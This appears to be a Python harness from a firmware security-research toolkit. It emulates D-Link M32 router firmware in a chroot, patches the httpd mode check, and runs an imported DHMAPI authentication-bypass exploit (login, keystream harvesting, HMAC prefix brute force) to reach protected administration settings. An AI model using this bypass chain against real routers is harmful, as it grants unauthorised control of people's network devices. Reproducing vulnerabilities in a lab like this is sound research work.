"""M32 A1 1.11B02 dynamic auth-logic scenario (learned 2026-12-25).

The M32 runtime only accepts the DHMAPI ``Login`` action while csman reports the
WirelessRouter mode (token 0x40).  Our review VM's csman state reported another
mode, so the normal request got HTTP 400 from sub_420D80.  Patching
sub_422A80 to ``mov w0,#0x40; ret`` makes Login reachable; the rest of the
chain is the reviewed DHMAPI auth bypass (the same helper used for M60).

The scenario is intentionally M32-specific: the mode-patch offset is tied to
httpd SHA-256 da9265...467bd8 and must not be used on another binary.

Run on the Linux VM as root (chroot is needed):
    sudo python -m mango.dynamic.m32_runtime_auth --rootfs /home/vboxuser/cross-fw/dlink-m32/rootfs
"""
from __future__ import annotations

import argparse
import contextlib
import hashlib
import json
import os
import signal
import socket
import subprocess
import time
from pathlib import Path

from mango.dynamic import m60_dhmapi

MODE_FUNCTION_IDA = 0x422A80
MODE_FILE_OFFSET = 0x22A80
MODE_WIRELESS_ROUTER = 0x40
# AArch64: mov w0, #0x40 ; ret
MODE_PATCH_BYTES = bytes.fromhex("00088052c0035fd6")

PROFILES = {
    "M32.1.11B02": {
        "name": "D-Link M32 A1 1.11B02",
        "httpd_sha256": "da9265da6dcc9f50b76d0a6d9ba578f260427c3f162cbd1abadf354a8a467bd8",
        "mode_function": "sub_422A80",
        "mode_function_ida": MODE_FUNCTION_IDA,
        "mode_patch_file_offset": MODE_FILE_OFFSET,
        "mode_expected_token": MODE_WIRELESS_ROUTER,
        "auth_function": "sub_423160",
        "login_action": "Login",
        "protected_action": "GetAdministrationSettings",
    },
    "R32.1.10B02": {
        "name": "D-Link R32 1.10B02",
        "httpd_sha256": "2a453738349ada7989b64307a7b1ccde620c5ca30f632b6984a0af9f8d314119",
    },
}


def detect_profile(rootfs) -> dict:
    root = Path(rootfs).resolve()
    actual = hashlib.sha256((root / "usr" / "bin" / "httpd").read_bytes()).hexdigest()
    for profile in PROFILES.values():
        if actual == profile["httpd_sha256"]:
            return profile
    raise ValueError(f"unreviewed M32 httpd SHA256: {actual} ({root})")


def apply_mode_patch(httpd_bytes: bytes) -> bytes:
    """Return a copy with sub_422A80 patched to return WirelessRouter."""
    if len(httpd_bytes) < MODE_FILE_OFFSET + len(MODE_PATCH_BYTES):
        raise ValueError("httpd too small for M32 mode patch")
    out = bytearray(httpd_bytes)
    out[MODE_FILE_OFFSET:MODE_FILE_OFFSET + len(MODE_PATCH_BYTES)] = MODE_PATCH_BYTES
    return bytes(out)


def _wait_socket(path: Path, timeout: float) -> bool:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if path.exists():
            return True
        time.sleep(0.1)
    return False


def _wait_tcp(host: str, port: int, timeout: float) -> bool:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            with socket.create_connection((host, port), timeout=0.3):
                return True
        except OSError:
            time.sleep(0.1)
    return False


class M32Harness:
    """Own csman/httpd for one M32 scenario; restore httpd bytes on exit.

    Requires root because the original firmware rootfs is root-owned and chroot
    is used.  This is the same startup sequence that was validated manually on
    the VM: clear stale csman sockets, start csmanuds, then httpd.
    """

    def __init__(self, rootfs, *, host="192.168.0.1", port=80,
                 timeout=8.0, log=print, mode_patch=True):
        self.root = Path(rootfs).resolve()
        self.host = host
        self.port = port
        self.timeout = timeout
        self.log = log
        self.mode_patch = mode_patch
        self.profile = None
        self._orig_httpd = None
        self._csman = None
        self._httpd = None

    def __enter__(self):
        if os.name != "posix" or os.geteuid() != 0:
            raise RuntimeError("M32Harness requires Linux root (use sudo)")
        if self.host not in ("127.0.0.1", "localhost"):
            from mango.dynamic import runtime_env
            runtime_env.ensure_host_address(self.host, log=self.log)
        self.profile = detect_profile(self.root)
        httpd_path = self.root / "usr" / "bin" / "httpd"
        if self.mode_patch:
            self._orig_httpd = httpd_path.read_bytes()
            httpd_path.write_bytes(apply_mode_patch(self._orig_httpd))

        # The hand-validated VM script stops the old qemu instances and removes
        # stale csman sockets; otherwise csmanuds may reuse a dead endpoint.
        subprocess.run(["pkill", "-f", "aarch64-binfmt-P /usr/bin/httpd"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        subprocess.run(["pkill", "-f", "/usr/sbin/csmanuds"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(0.5)
        csdir = self.root / "tmp" / "csman"
        for name in ("s", "socket_type", "csman_exit_signal"):
            try:
                (csdir / name).unlink()
            except OSError:
                pass
        for p in csdir.glob("csm-*"):
            try:
                p.unlink()
            except OSError:
                pass
        (self.root / "dev").mkdir(exist_ok=True)
        (self.root / "dev" / "mtd3").touch(exist_ok=True)
        (self.root / "var" / "run").mkdir(parents=True, exist_ok=True)
        (self.root / "tmp" / "usb").mkdir(parents=True, exist_ok=True)

        self._csman = subprocess.Popen(
            ["chroot", str(self.root), "/usr/sbin/csmanuds",
             "-p", "/var/run/csman.pid"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True)
        if not _wait_socket(csdir / "s", max(5.0, self.timeout)):
            raise RuntimeError("M32 csmanuds socket did not appear")
        time.sleep(0.3)
        self._httpd = subprocess.Popen(
            ["chroot", str(self.root), "/usr/bin/httpd"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True)
        if not _wait_tcp(self.host, self.port, max(5.0, self.timeout)):
            raise RuntimeError(f"M32 httpd did not listen on {self.host}:{self.port}")
        return self

    def __exit__(self, exc_type, exc, tb):
        for proc in (self._httpd, self._csman):
            if proc is None:
                continue
            try:
                os.killpg(proc.pid, signal.SIGTERM)
            except OSError:
                pass
        for proc in (self._httpd, self._csman):
            if proc is None:
                continue
            try:
                proc.wait(timeout=2)
            except subprocess.TimeoutExpired:
                try:
                    os.killpg(proc.pid, signal.SIGKILL)
                except OSError:
                    pass
        # qemu-binfmt can leave a child outside the wrapper's process group;
        # clean the known M32 daemons after our scenario (we already owned them).
        subprocess.run(["pkill", "-f", "aarch64-binfmt-P /usr/bin/httpd"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        subprocess.run(["pkill", "-f", "/usr/sbin/csmanuds"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        if self._orig_httpd is not None:
            (self.root / "usr" / "bin" / "httpd").write_bytes(self._orig_httpd)
        return False


def run_scenario(rootfs, *, host="192.168.0.1", port=80,
                 timeout=8.0, log=print) -> dict:
    """Run the M32 WirelessRouter-mode → DHMAPI prefix-bypass scenario."""
    with M32Harness(rootfs, host=host, port=port, timeout=timeout, log=log):
        exploit = m60_dhmapi.DHMAPIExploit(f"http://{host}:{port}", 5.0)
        deadline = time.monotonic() + max(60.0, timeout * 4)
        uid = exploit.login_request(deadline)
        fields, keystream = exploit.harvest_device_settings_and_keystream(uid, deadline)
        _, status, _, resp = exploit.call_protected(
            uid, keystream, "GetAdministrationSettings",
            m60_dhmapi.soap("<GetAdministrationSettings></GetAdministrationSettings>"),
            deadline)
    result = m60_dhmapi.extract_xml_value(resp, "GetAdministrationSettingsResult") or ""
    passed = status == 200 and result == "OK"
    return {
        "scenario": "m32-auth-logic-sub423160-wireless-router",
        "function": "sub_423160", "profile": "D-Link M32 A1 1.11B02",
        "passed": passed, "status": "reproduced" if passed else "no-hit",
        "http": status, "body_len": len(resp), "result": result,
        "uid_len": len(uid), "keystream_len": len(keystream),
        "device_fields": fields,
        "evidence": "mode patched sub_422A80 -> WirelessRouter(0x40); "
                    "Login request + keystream + HMAC prefix brute got GetAdministrationSettings",
        "harness": ["M32 mode patch sub_422A80=0x40 (WirelessRouter)"],
        "note": "requires M32 rootfs root/chroot; httpd bytes restored on exit",
    }


SCENARIOS = {
    "auth-logic-sub423160": {
        "function": "sub_423160",
        "requires_root": True,
        "requires_mode_patch": True,
    },
}


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--rootfs", required=True)
    parser.add_argument("--host", default="192.168.0.1")
    parser.add_argument("--port", type=int, default=80)
    parser.add_argument("--timeout", type=float, default=8.0)
    parser.add_argument("--scenario", choices=list(SCENARIOS), default="auth-logic-sub423160")
    args = parser.parse_args(argv)
    result = run_scenario(args.rootfs, host=args.host, port=args.port,
                          timeout=args.timeout)
    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0 if result["passed"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
